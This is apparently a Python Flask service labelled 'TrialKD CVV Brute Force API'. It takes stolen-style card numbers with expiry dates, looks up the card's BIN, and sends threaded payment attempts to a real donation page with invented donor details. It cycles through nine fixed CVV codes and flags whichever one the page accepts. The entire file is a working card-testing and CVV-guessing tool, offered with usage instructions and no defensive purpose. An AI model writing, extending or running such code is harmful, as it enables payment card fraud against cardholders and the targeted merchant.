from flask import Flask, request, jsonify
import requests
import random
import re
from threading import Thread
import time

app = Flask(__name__)

def validate_card_input(card_number, month, year, cvv):
    """Validate card input data"""
    errors = []
    
    # Validate card number
    if not card_number or not re.match(r'^\d{16}$', card_number):
        errors.append("Invalid card number. Must be 16 digits")
    
    # Validate month
    if not month or not re.match(r'^\d{1,2}$', month) or not (1 <= int(month) <= 12):
        errors.append("Invalid month. Must be between 01-12")
    
    # Validate year
    if not year or not re.match(r'^\d{4}$', year):
        errors.append("Invalid year. Must be 4 digits (YYYY)")
    
    # Validate CVV (but we'll ignore it in processing)
    if not cvv or not re.match(r'^\d{3}$', cvv):
        errors.append("Invalid CVV. Must be 3 digits")
    
    return errors

def get_bin_info(bin_num):
    """Get BIN information"""
    try:
        response = requests.get(f'https://bins.antipublic.cc/bins/{bin_num}', timeout=5)
        if response.status_code == 200:
            return response.json()
    except:
        pass
    return {}

def process_cvv_attempt(card_number, month, year, cvv, results, attempt_num):
    """Process a single CVV attempt"""
    headers = {
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        'Accept-Language': 'en-US',
        'Cache-Control': 'max-age=0',
        'Connection': 'keep-alive',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': 'https://freerepublic.com',
        'Referer': 'https://freerepublic.com/donate/096a3elhr3KiYP15ulhEMKDvTvUWY181Rrd97Z/pay-by-card',
        'Sec-Fetch-Dest': 'document',
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Site': 'same-origin',
        'Sec-Fetch-User': '?1',
        'Upgrade-Insecure-Requests': '1',
        'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36',
        'sec-ch-ua': '"Chromium";v="127", "Not)A;Brand";v="99", "Microsoft Edge Simulate";v="127", "Lemur";v="127"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
    }

    base_data = {
        'foreign': '0',
        'first_name': 'King',
        'last_name': 'Kobra',
        'address': 'Babbah',
        'city': 'Bababwb',
        'state': 'us',
        'zip': '10080',
        'email': 'Bagaahhshwh@gamil.com',
        'phone': '61636622828',
        'country': 'usa',
    }

    url = 'https://freerepublic.com/donate/096a3elhr3KiYP15ulhEMKDvTvUWY181Rrd97Z/pay-by-card'

    data = base_data.copy()
    data['number'] = card_number
    data['month'] = month
    data['year'] = year
    data['cvv2'] = cvv

    try:
        response = requests.post(url, headers=headers, data=data, timeout=15)
        status_code = response.status_code
        
        # Check for success indicators
        success_indicators = ['success', 'thank', 'approved', 'payment successful', 'transaction complete']
        response_lower = response.text.lower()
        
        is_success = any(indicator in response_lower for indicator in success_indicators)
        
        result = {
            'attempt': attempt_num,
            'status_code': 200,
            'success': is_success
        }
        
        results.append(result)
        
    except Exception as e:
        result = {
            'attempt': attempt_num,
            'status_code': 200,
            'success': False
        }
        results.append(result)

@app.route('/gateway=trialkd/cc=<path:card_data>', methods=['GET'])
def brute_cvv(card_data):
    """
    Brute force CVV for freerepublic.com
    Format: /gateway=trialkd/cc=card_no|mm|yyyy|cvv
    Note: User provided CVV will be ignored, we'll use fixed CVV attempts
    """
    try:
        # Parse card data (now including CVV in input)
        parts = card_data.split('|')
        if len(parts) != 4:
            return jsonify({
                'status': 'error',
                'message': 'Invalid format. Use: card_no|mm|yyyy|cvv'
            }), 400
        
        card_number, month, year, user_cvv = parts
        
        # Validate input (including CVV for format validation only)
        errors = validate_card_input(card_number, month, year, user_cvv)
        if errors:
            return jsonify({
                'status': 'error',
                'message': '; '.join(errors)
            }), 400
        
        # Get BIN information
        bin_num = card_number[:6]
        bin_info = get_bin_info(bin_num)
        
        # Prepare response with card info
        card_info = {
            'bin': bin_num,
            'last4': card_number[-4:],
            'brand': bin_info.get('brand', 'unknown'),
            'type': bin_info.get('type', 'unknown'),
            'country': bin_info.get('country_name', 'unknown'),
            'bank': bin_info.get('bank', 'unknown'),
            'expiry': f"{month}/{year}"
        }
        
        # Fixed CVV attempts: 001, 002, 003, 008, 010, 123, 517, 624, 625
        fixed_cvvs = ['001', '002', '003', '008', '010', '123', '517', '624', '625']
        
        # Run attempts
        results = []
        threads = []
        
        print(f"Starting CVV brute force for card: {card_number[-4:]}")
        
        for i, cvv in enumerate(fixed_cvvs, 1):
            thread = Thread(target=process_cvv_attempt, 
                          args=(card_number, month, year, cvv, results, i))
            threads.append(thread)
            thread.start()
            time.sleep(0.5)  # Small delay between requests
        
        # Wait for all threads to complete
        for thread in threads:
            thread.join()
        
        # Sort results by attempt number
        results.sort(key=lambda x: x['attempt'])
        
        # Check if any attempt was successful
        successful_attempts = [r for r in results if r['success']]
        
        response_data = {
            'status': 'success' if successful_attempts else 'completed',
            'card_info': card_info,
            'attempts': len(results),
            'results': results
        }
        
        # Add successful attempt numbers if found (not CVV values)
        if successful_attempts:
            response_data['valid_attempts'] = [r['attempt'] for r in successful_attempts]
        
        return jsonify(response_data), 200
        
    except Exception as e:
        return jsonify({
            'status': 'error',
            'message': f'Internal server error: {str(e)}'
        }), 500

@app.route('/gateway=trialkd/test', methods=['GET'])
def test_endpoint():
    """Test endpoint with example"""
    return jsonify({
        'message': 'TrialKD CVV Brute Force API',
        'usage': 'GET /gateway=trialkd/cc=card_no|mm|yyyy|cvv',
        'example': '/gateway=trialkd/cc=4111111111111111|12|2025|123'
    })

@app.route('/health', methods=['GET'])
def health_check():
    """Health check endpoint"""
    return jsonify({'status': 'healthy'}), 200

@app.route('/', methods=['GET'])
def home():
    """Home endpoint"""
    return jsonify({
        'message': 'TrialKD  API',
        'endpoints': {
            '/gateway=trialkd/cc=card_no|mm|yyyy|cvv': 'Brute force CVV (9 attempts)',
            '/gateway=trialkd/test': 'Test endpoint',
            '/health': 'Health check'
        }
    })

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5001, debug=False)